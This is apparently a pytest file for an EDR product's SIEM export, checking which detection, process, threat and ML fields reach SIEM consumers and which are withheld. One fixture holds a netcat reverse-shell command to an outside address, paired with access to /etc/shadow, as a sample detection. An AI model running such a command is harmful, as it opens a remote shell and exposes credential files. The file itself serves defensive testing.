"""SIEM export of alerts and events: the additive detection block, the case and the device platform.

The collector API is consumed by SIEM pipelines that normalise to OCSF; what a detection is about (process, file,
verdict, ML) has to reach them, and nothing outside the allowlist may (lineage, RansomGuard detail, ML features).
The fields that existed before keep their names and values: a consumer of the first release sees only new keys.
"""

import json
import uuid
from datetime import timedelta

from openedr.models import Alert
from openedr.siem_export import detection_view
from openedr.timeutil import iso, utc_now
from tests.agent_rows import detection, process
from tests.conftest import auth, enroll, feed_request, login, make_enrollment_token, make_tenant, make_user

FIRST_RELEASE_KEYS = {
    "id",
    "device_id",
    "hostname",
    "device_os",
    "title",
    "severity",
    "source",
    "status",
    "policy_id",
    "mitre",
    "observed_at",
    "first_seen",
    "last_seen",
    "updated_at",
}
GUID = "1a2b3c4d:4242:987654"
PARENT_GUID = "1a2b3c4d:1:12"
SHA = "ab" * 32


def _alert(source: str = "detection", summary: dict | None = None, raw: dict | None = None) -> Alert:
    return Alert(source=source, summary=summary or {}, raw=raw or {})


def test_behavioural_detection_exports_process_parent_and_target_with_the_image_hash():
    view = detection_view(
        _alert(
            summary={
                "pid": "4242",
                "ppid": "1",
                "exe": "/usr/bin/nc",
                "cmdline": "nc -e /bin/sh 192.0.2.9 4444",
                "user": "root",
                "sha256": SHA.upper(),
                "process_guid": GUID,
                "parent_guid": PARENT_GUID,
                "parent_exe": "/usr/bin/bash",
                "parent_cmdline": "bash -i",
                "target_kind": "file",
                "target_path": "/etc/shadow",
                "threat_source": "rules",
                "rule_id": "PROD-shell",
                "context": {
                    "process": {"guid": GUID, "pid": 4242, "start": 1762000000},
                    "parent": {"pid": 1},
                    "user": {"uid": "0"},
                    "lineage": [{"pid": 4242}],
                },
            }
        )
    )
    assert view["process"] == {
        "pid": 4242,
        "ppid": 1,
        "guid": GUID,
        "path": "/usr/bin/nc",
        "cmdline": "nc -e /bin/sh 192.0.2.9 4444",
        "user": "root",
        "uid": "0",
        "start": 1762000000,
        "sha256": SHA,
    }
    assert view["parent"] == {"pid": 1, "guid": PARENT_GUID, "path": "/usr/bin/bash", "cmdline": "bash -i"}
    assert view["file"] == {"path": "/etc/shadow"}, "the hash of a behavioural detection is the process image's"
    assert view["threat"] == {"source": "rules", "rule_id": "PROD-shell"}
    assert "ml" not in view and "lineage" not in json.dumps(view)


def test_av_verdict_exports_the_detected_file_and_the_flags_as_booleans():
    view = detection_view(
        _alert(
            source="av",
            summary={
                "kind": "clean",
                "threat_name": "EICAR-Test",
                "threat_type": "malware",
                "path": "/home/user/eicar.com",
                "sha256": SHA,
                "pid": "",
                "blocked": "sim",
                "detect_only": "false",
                "reputation_score": "5",
                "ransomware": {"files": ["/x"]},
            },
        )
    )
    assert view["file"] == {"path": "/home/user/eicar.com", "sha256": SHA}
    assert "process" not in view, "an AV row without context has no process of its own"
    assert view["threat"] == {
        "name": "EICAR-Test",
        "type": "malware",
        "reputation_score": 5,
        "blocked": True,
        "detect_only": False,
    }
    assert "ransomware" not in json.dumps(view)


def test_ml_fields_come_from_the_k6_block_and_the_windows_pe_row_but_never_the_features():
    linux = detection_view(
        _alert(
            source="av",
            summary={
                "ml": {"extractor": "elf-v1", "features_b64": "AQID", "score": 0.91, "model": "m-1", "mode": "report"}
            },
        )
    )
    assert linux["ml"] == {"score": 0.91, "model": "m-1", "mode": "report", "extractor": "elf-v1"}
    windows = detection_view(
        _alert(
            summary={"threat_source": "ml", "rule_id": "ml:pe-2"},
            raw={
                "ml_score": "0.987654",
                "ml_band": "block",
                "ml_model": "pe-2",
                "ml_mode": "alert",
                "ml_extractor": "pe-v1",
                "engine_verdict": "allowed",
                "ml_features_b64": "AQID",
            },
        )
    )
    assert windows["ml"] == {
        "score": 0.987654,
        "band": "block",
        "model": "pe-2",
        "mode": "alert",
        "extractor": "pe-v1",
        "engine_verdict": "allowed",
    }
    assert "AQID" not in json.dumps([linux, windows])


def test_malformed_agent_values_are_left_out_instead_of_exported():
    view = detection_view(
        _alert(
            summary={
                "pid": "-1",
                "process_guid": "not-a-guid",
                "sha256": "abc",
                "threat_type": "x" * 500,
                "blocked": "maybe",
                "ml": {"score": 7, "model": "bad model!", "mode": "turbo"},
            },
            raw={"ml_band": "<script>", "engine_verdict": "whatever", "ml_score": "NaN"},
        )
    )
    assert view == {}, view


def test_empty_summary_is_an_empty_block():
    assert detection_view(_alert(source="platform")) == {}


def _account(api, tenant, role):
    _, name = make_user(tenant, role)
    return auth(login(api, name))


def _send(gw, device, rows, number):
    body, headers = feed_request(device, rows, batch_id=number)
    result = gw.post(f"/devices/{device['device_id']}/feeds/scheduled_query", content=body, headers=headers)
    assert result.status_code == 202, result.text


def test_collector_alerts_keep_the_first_release_fields_and_add_the_detection_block(api, gw):
    tenant = make_tenant()
    admin = _account(api, tenant, "admin")
    device = enroll(gw, make_enrollment_token(tenant), hostname="ws-01.example.com", os="windows")
    row = detection(f"win-mlpe-{uuid.uuid4().hex}", 4242, sha256=SHA, mitre="T1204.002")
    row["columns"].update(
        {
            "process_guid": "win:4242:133000000000000000",
            "threat_source": "ml",
            "threat_type": "malware",
            "rule_id": "ml:pe-2",
            "ml_score": "0.987654",
            "ml_band": "block",
            "ml_model": "pe-2",
            "ml_mode": "alert",
            "engine_verdict": "allowed",
        }
    )
    _send(gw, device, [row], 1)
    token = auth(
        api.post("/api/service-accounts", headers=admin, json={"name": "SIEM", "scopes": ["alerts:read"]}).json()[
            "token"
        ]
    )
    window = {"from": iso(utc_now() - timedelta(minutes=5)), "to": iso(utc_now() + timedelta(seconds=2))}
    page = api.get("/api/integrations/v1/alerts", headers=token, params=window)
    assert page.status_code == 200, page.text
    (alert,) = page.json()["items"]
    assert set(alert) >= FIRST_RELEASE_KEYS
    assert alert["hostname"] == "ws-01.example.com" and alert["device_os"] == "windows"
    assert alert["mitre"] == ["T1204.002"] and alert["severity"] == "high"
    assert alert["case_id"] is None and alert["closed_at"] is None
    assert alert["created_at"].endswith("Z") and alert["updated_at"].endswith("Z")
    assert alert["external_id"] == row["columns"]["alert_id"] and alert["event_id"]
    det = alert["detection"]
    assert det["process"]["guid"] == "win:4242:133000000000000000"
    assert det["process"]["pid"] == 4242 and det["process"]["sha256"] == SHA
    assert det["threat"]["source"] == "ml" and det["threat"]["rule_id"] == "ml:pe-2"
    assert det["ml"] == {
        "score": 0.987654,
        "band": "block",
        "model": "pe-2",
        "mode": "alert",
        "engine_verdict": "allowed",
    }
    assert "summary" not in alert and "raw" not in alert


def test_collector_events_carry_the_device_platform(api, gw):
    tenant = make_tenant()
    admin = _account(api, tenant, "admin")
    device = enroll(gw, make_enrollment_token(tenant), hostname="srv-01.example.com")
    _send(gw, device, [process(4242, 1, "/usr/bin/curl", "curl https://www.example.com", guid=GUID)], 1)
    created = api.post(
        "/api/service-accounts",
        headers=admin,
        json={"name": "SIEM", "scopes": ["events:read"], "feeds": ["process_events"]},
    ).json()
    window = {
        "from": iso(utc_now() - timedelta(minutes=5)),
        "to": iso(utc_now() + timedelta(seconds=2)),
        "feed": "process_events",
    }
    page = api.get("/api/integrations/v1/events", headers=auth(created["token"]), params=window)
    assert page.status_code == 200, page.text
    (event,) = page.json()["items"]
    assert event["hostname"] == "srv-01.example.com" and event["device_os"] == "linux"
    assert event["columns"]["process_guid"] == GUID and event["received_at"].endswith("Z")
